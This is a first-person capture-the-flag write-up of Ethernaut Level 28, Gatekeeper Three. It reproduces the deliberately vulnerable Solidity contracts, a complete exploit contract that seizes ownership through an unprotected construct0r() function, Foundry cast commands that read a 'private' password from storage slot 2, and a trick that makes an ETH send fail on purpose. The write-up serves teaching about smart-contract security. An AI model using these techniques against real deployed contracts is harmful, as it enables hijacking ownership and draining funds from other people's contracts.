# Ethernaut Level 28 — Gatekeeper Three

## Introduction

**Gatekeeper Three** is Level 28 of OpenZeppelin's Ethernaut Web3 CTF.

The objective of this level is to pass three access-control gates and successfully enter the contract.

At first, the contract looks like a combination of different access restrictions. After inspecting the source code, I found that each gate checks something different:

- Gate 1 checks `msg.sender` and `tx.origin`.
- Gate 2 checks whether an allowance has been granted using a password.
- Gate 3 checks the contract's ETH balance and whether sending ETH to the owner fails.
### What this level teaches

- Difference between `msg.sender` and `tx.origin`
- How contract references work in Solidity
- Deploying contracts using the `new` keyword
- How `block.timestamp` works
- How Solidity stores state variables in storage slots
- Why `private` variables are not actually secret
- How Solidity's `send()` function works
- How to make an ETH transfer fail intentionally
- How multiple access-control modifiers can be bypassed through contract interactions

---

## Objective

The goal is to successfully execute the `enter()` function and set the `entrant` variable to my wallet address.

The contract uses three modifiers:

```solidity
function enter() public gateOne gateTwo gateThree {
    entrant = tx.origin;
}
```

To complete the level, all three gates must be passed.

---

## 1. Inspecting the GatekeeperThree Contract

I first went through the original contract to understand how the three gates work and what conditions need to be satisfied.

The main contract is:

```solidity
contract GatekeeperThree {
    address public owner;
    address public entrant;
    bool public allowEntrance;

    SimpleTrick public trick;

    function construct0r() public {
        owner = msg.sender;
    }

    modifier gateOne() {
        require(msg.sender == owner);
        require(tx.origin != owner);
        _;
    }

    modifier gateTwo() {
        require(allowEntrance == true);
        _;
    }

    modifier gateThree() {
        if (
            address(this).balance > 0.001 ether &&
            payable(owner).send(0.001 ether) == false
        ) {
            _;
        }
    }

    function getAllowance(uint256 _password) public {
        if (trick.checkPassword(_password)) {
            allowEntrance = true;
        }
    }

    function createTrick() public {
        trick = new SimpleTrick(payable(address(this)));
        trick.trickInit();
    }

    function enter() public gateOne gateTwo gateThree {
        entrant = tx.origin;
    }

    receive() external payable {}
}
```

I broke down each gate separately before building the exploit.

### `owner`

```solidity
address public owner;
```

This stores the address that owns the GatekeeperThree contract.

The owner is assigned through:

```solidity
function construct0r() public {
    owner = msg.sender;
}
```

One important observation is that `construct0r()` is public and does not have any access restriction.

This means I can call it from my attack contract and make the attack contract the owner.

### Gate 1 — `gateOne`

```solidity
modifier gateOne() {
    require(msg.sender == owner);
    require(tx.origin != owner);
    _;
}
```

This modifier checks two conditions:

1. The immediate caller must be the owner.
2. The original transaction sender must not be the owner.

I cannot simply call `enter()` directly from my wallet because both `msg.sender` and `tx.origin` would be my wallet address.

Instead, I make my attack contract the owner and call `enter()` through it.

When my wallet calls the attack contract:

- `msg.sender` inside GatekeeperThree is the attack contract.
- `tx.origin` is my wallet.
- `owner` is the attack contract.

Both conditions are satisfied.

### Gate 2 — `gateTwo`

```solidity
modifier gateTwo() {
    require(allowEntrance == true);
    _;
}
```

This gate simply checks whether `allowEntrance` is set to `true`.

Initially, it is `false`.

To change it, I need to understand the `getAllowance()` function and the `SimpleTrick` contract.

### Gate 3 — `gateThree`

```solidity
modifier gateThree() {
    if (
        address(this).balance > 0.001 ether &&
        payable(owner).send(0.001 ether) == false
    ) {
        _;
    }
}
```

This gate checks two conditions.

First:

```solidity
address(this).balance > 0.001 ether
```

The GatekeeperThree contract must hold more than 0.001 ETH.

Second:

```solidity
payable(owner).send(0.001 ether) == false
```

Sending 0.001 ETH to the owner must fail.

Since I control the owner address through my attack contract, I can make this transfer fail by not implementing a payable `receive()` or `fallback()` function in my attack contract.

This allows Gate 3 to pass.

---

## 2. Understanding the SimpleTrick Contract

Before dealing with the password, I needed to understand how the `SimpleTrick` contract is deployed and connected to GatekeeperThree.

The source code is:

```solidity
contract SimpleTrick {
    GatekeeperThree public target;
    address public trick;
    uint256 private password = block.timestamp;

    constructor(address payable _target) {
        target = GatekeeperThree(_target);
    }

    function checkPassword(uint256 _password) public returns (bool) {
        if (_password == password) {
            return true;
        }

        password = block.timestamp;
        return false;
    }

    function trickInit() public {
        trick = address(this);
    }

    function trickyTrick() public {
        if (address(this) == msg.sender && address(this) != trick) {
            target.getAllowance(password);
        }
    }
}
```

### `target`

```solidity
GatekeeperThree public target;
```

This stores a reference to the GatekeeperThree contract.

It allows SimpleTrick to interact with the actual challenge contract.

### `password`

```solidity
uint256 private password = block.timestamp;
```

This is the important variable in this contract.

`block.timestamp` is a global Solidity variable that returns the Unix timestamp of the current block in seconds.

When SimpleTrick is deployed, the timestamp of that block is stored as the password.

The variable is declared `private`, so Solidity does not generate a public getter for it.

However, `private` only restricts access through Solidity's contract interface. It does not hide the underlying blockchain storage.

I can still retrieve the value directly from its storage slot.

### `checkPassword()`

```solidity
function checkPassword(uint256 _password) public returns (bool) {
    if (_password == password) {
        return true;
    }

    password = block.timestamp;
    return false;
}
```

This function compares the supplied password with the stored password.

If the values match, it returns `true`.

If the password is incorrect, it updates the stored password to the current block timestamp and returns `false`.

This is why I needed to retrieve the correct value instead of guessing.

### `trickInit()`

```solidity
function trickInit() public {
    trick = address(this);
}
```

This assigns the address of the SimpleTrick contract to its own `trick` variable.

It is called automatically when GatekeeperThree creates the SimpleTrick instance.

### `trickyTrick()`

```solidity
function trickyTrick() public {
    if (address(this) == msg.sender && address(this) != trick) {
        target.getAllowance(password);
    }
}
```

This function checks two conditions:

1. SimpleTrick must call itself.
2. Its own address must not equal the value stored in `trick`.

The first condition can be satisfied through an external self-call:

```solidity
this.trickyTrick();
```

However, `trickInit()` already sets `trick` to `address(this)`.

Therefore, the second condition is false after normal initialization.

I do not need this function for the exploit because I can retrieve the password directly from storage and call `getAllowance()` myself.

---

## 3. Understanding How `createTrick()` Works

This function is important because it deploys the SimpleTrick contract.

```solidity
function createTrick() public {
    trick = new SimpleTrick(payable(address(this)));
    trick.trickInit();
}
```

I initially needed to understand exactly what happens when this function executes.

### Deploying SimpleTrick

```solidity
trick = new SimpleTrick(payable(address(this)));
```

The `new` keyword deploys a completely new instance of the SimpleTrick contract.

Since this function belongs to GatekeeperThree, `address(this)` refers to GatekeeperThree's own address.

That address is passed to the SimpleTrick constructor.

For example, assuming:

```text
GatekeeperThree address = 0x1111
SimpleTrick address      = 0x3333
```

The constructor receives `0x1111`:

```solidity
constructor(address payable _target) {
    target = GatekeeperThree(_target);
}
```

So SimpleTrick stores the GatekeeperThree address in its `target` variable.

The newly deployed SimpleTrick receives its own separate address, `0x3333`.

### Calling `trickInit()`

After deployment, the next line executes:

```solidity
trick.trickInit();
```

This calls `trickInit()` on the newly deployed SimpleTrick contract.

Inside that function:

```solidity
trick = address(this);
```

Here, `address(this)` refers to SimpleTrick itself.

Therefore, its own `trick` variable gets assigned its address.

There are actually two different variables named `trick`:

- `GatekeeperThree.trick` stores the address/reference of the deployed SimpleTrick contract.
- `SimpleTrick.trick` stores its own address.

These are separate state variables belonging to two different contracts.

### Why do I need `createTrick()`?

Look at the following function in GatekeeperThree:

```solidity
function getAllowance(uint256 _password) public {
    if (trick.checkPassword(_password)) {
        allowEntrance = true;
    }
}
```

GatekeeperThree needs an existing SimpleTrick contract to call `checkPassword()`.

Initially, its `trick` variable points to the zero address.

Calling `createTrick()` deploys SimpleTrick and stores its address in GatekeeperThree.

Without this deployment, the password validation cannot work.

---

## 4. Retrieving the Private Password from Storage

Now that I understood how SimpleTrick is deployed, I needed to retrieve its password.

The important part is:

```solidity
uint256 private password = block.timestamp;
```

Even though the variable is private, its value is stored on the blockchain.

I inspected the storage layout of SimpleTrick.

### Storage layout

The state variables are declared in this order:

```solidity
GatekeeperThree public target;
address public trick;
uint256 private password = block.timestamp;
```

Their storage slots are:

| Storage slot | Variable | Type |
|---|---|---|
| 0 | `target` | Contract address |
| 1 | `trick` | address |
| 2 | `password` | uint256 |

Therefore, the password is stored in **slot 2**.

I used Foundry's `cast storage` command to retrieve it:

```bash
cast storage <SIMPLETRICK_ADDRESS> 2 --rpc-url <RPC_URL>
```

This returns the raw hexadecimal value stored in slot 2.

To convert it into decimal, I used:

```bash
cast to-dec <HEX_VALUE>
```

The resulting decimal value is the password required by `getAllowance()`.

One important detail: I must read storage slot 2 from the deployed **SimpleTrick contract**, not from GatekeeperThree.

---

## 5. Building the Exploit Contract

After understanding all three gates and retrieving the password, I created a separate attack contract.

My exploit contract is:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IGatekeeperThree {
    function construct0r() external;
    function createTrick() external;
    function getAllowance(uint256 _password) external;
    function enter() external;
}

contract GatekeeperThreeAttack {
    IGatekeeperThree public target;

    constructor(address payable _target) {
        target = IGatekeeperThree(_target);

        // Make this attack contract the owner.
        target.construct0r();

        // Deploy SimpleTrick through GatekeeperThree.
        target.createTrick();
    }

    function attack(uint256 _password) external payable {
        // Fund GatekeeperThree with more than 0.001 ETH.
        require(msg.value > 0.001 ether, "Send more ETH");

        (bool success, ) = address(target).call{value: msg.value}("");
        require(success, "Funding failed");

        // Unlock Gate 2 using the private password.
        target.getAllowance(_password);

        // Pass all three gates.
        target.enter();
    }
}
```

---

## 6. Understanding the Exploit Contract

### Interface

```solidity
interface IGatekeeperThree {
    function construct0r() external;
    function createTrick() external;
    function getAllowance(uint256 _password) external;
    function enter() external;
}
```

I created an interface containing the functions that my attack contract needs to call on the original GatekeeperThree contract.

This allows my attack contract to interact with the already deployed challenge instance without redeclaring the entire original contract.

### Target reference

```solidity
IGatekeeperThree public target;
```

This stores a reference to the deployed GatekeeperThree instance.

The constructor receives its address:

```solidity
constructor(address payable _target) {
    target = IGatekeeperThree(_target);
```

I convert the supplied address into an `IGatekeeperThree` contract reference.

### Making the attack contract the owner

```solidity
target.construct0r();
```

This is the first important operation.

When my attack contract calls `construct0r()`, the `msg.sender` inside GatekeeperThree is my attack contract.

Therefore:

```solidity
owner = msg.sender;
```

sets the attack contract as the owner.

This prepares us to pass Gate 1.

### Creating SimpleTrick

```solidity
target.createTrick();
```

This deploys the SimpleTrick contract through GatekeeperThree and stores its address in the target's `trick` variable.

It is required because `getAllowance()` uses SimpleTrick to validate the password.

### Funding GatekeeperThree

Inside the attack function:

```solidity
require(msg.value > 0.001 ether, "Send more ETH");
```

I make sure that the transaction sends more than 0.001 ETH.

Then:

```solidity
(bool success, ) = address(target).call{value: msg.value}("");
require(success, "Funding failed");
```

This sends the ETH to GatekeeperThree.

The original contract has a payable `receive()` function, so it can accept this transfer.

Now the balance condition in Gate 3 is satisfied.

### Unlocking Gate 2

```solidity
target.getAllowance(_password);
```

I pass the password retrieved from SimpleTrick's storage slot 2.

Inside GatekeeperThree, this executes:

```solidity
if (trick.checkPassword(_password)) {
    allowEntrance = true;
}
```

Since the supplied password matches the stored value, `checkPassword()` returns `true`.

As a result:

```solidity
allowEntrance = true;
```

Gate 2 is now passed.

### Calling `enter()`

```solidity
target.enter();
```

This is the final step.

The attack contract calls `enter()` on GatekeeperThree.

All three gate conditions must now be satisfied.

---

## 7. Understanding Why Gate 3 Passes

This was the most important part of the exploit contract.

Remember the original condition:

```solidity
payable(owner).send(0.001 ether) == false
```

We already made our attack contract the owner.

But why does sending ETH to our attack contract fail?

The attack contract does not implement either of these functions:

```solidity
receive() external payable {}
```

```solidity
fallback() external payable {}
```

When GatekeeperThree attempts to send 0.001 ETH to the attack contract, there is no payable function available to receive the ETH.

Therefore, `send()` returns `false`.

The condition becomes:

```solidity
false == false
```

Which evaluates to `true`.

Since the target contract also holds more than 0.001 ETH, Gate 3 passes.

The absence of a payable `receive()` or `fallback()` function is intentional.

---

## 8. Complete Execution Flow

The entire exploit follows this sequence:

```text
Deploy GatekeeperThree
        |
        v
Deploy GatekeeperThreeAttack
        |
        v
Attack constructor executes
        |
        v
Call construct0r()
        |
        v
Attack contract becomes owner
        |
        v
Call createTrick()
        |
        v
SimpleTrick gets deployed
        |
        v
SimpleTrick address stored in GatekeeperThree
        |
        v
Read SimpleTrick storage slot 2
        |
        v
Retrieve private password
        |
        v
Call attack(password) with more than 0.001 ETH
        |
        v
Fund GatekeeperThree
        |
        v
Call getAllowance(password)
        |
        v
checkPassword() returns true
        |
        v
allowEntrance = true
        |
        v
Call enter()
        |
        v
Gate 1 passes
        |
        v
Gate 2 passes
        |
        v
Gate 3 passes
        |
        v
entrant = tx.origin
        |
        v
Level completed
```

---

## 9. Deploying and Executing the Exploit

I followed these steps in Remix.

### Step 1 — Deploy GatekeeperThree

I deployed the original GatekeeperThree contract.

### Step 2 — Deploy the attack contract

I deployed `GatekeeperThreeAttack` and supplied the address of my deployed GatekeeperThree instance to its constructor.

During deployment, the constructor automatically:

- Calls `construct0r()` to make the attack contract the owner.
- Calls `createTrick()` to deploy SimpleTrick.

### Step 3 — Retrieve the SimpleTrick address

I called the `trick()` getter on GatekeeperThree.

This returned the address of the newly deployed SimpleTrick contract.

### Step 4 — Read the password

Using Foundry:

```bash
cast storage <SIMPLETRICK_ADDRESS> 2 --rpc-url <RPC_URL>
```

I retrieved the value from storage slot 2.

Then I converted it to decimal:

```bash
cast to-dec <HEX_VALUE>
```

### Step 5 — Execute the attack

I called:

```solidity
attack(password)
```

I supplied the retrieved password as the argument and set the transaction value to:

```text
0.002 ETH
```

The attack function funded GatekeeperThree, unlocked the allowance and called `enter()`.

### Step 6 — Verify completion

Finally, I called:

```solidity
entrant()
```

on GatekeeperThree.

It returned my wallet address, confirming that all three gates had been passed successfully.

---

## 10. Completing the Level

The main lesson from this level was understanding how different Solidity features interact.

I used a contract as the owner to satisfy Gate 1, retrieved a supposedly private password directly from storage to satisfy Gate 2, and deliberately made an ETH transfer fail to satisfy Gate 3.

I also understood why `createTrick()` was necessary even though I never needed to use `trickyTrick()`.

The important takeaway is that Solidity's `private` visibility does not make blockchain data secret, and contract interactions can be used to satisfy access-control conditions that would be difficult or impossible to pass directly from an externally owned account.

---

## Level 28 — Completed ✅
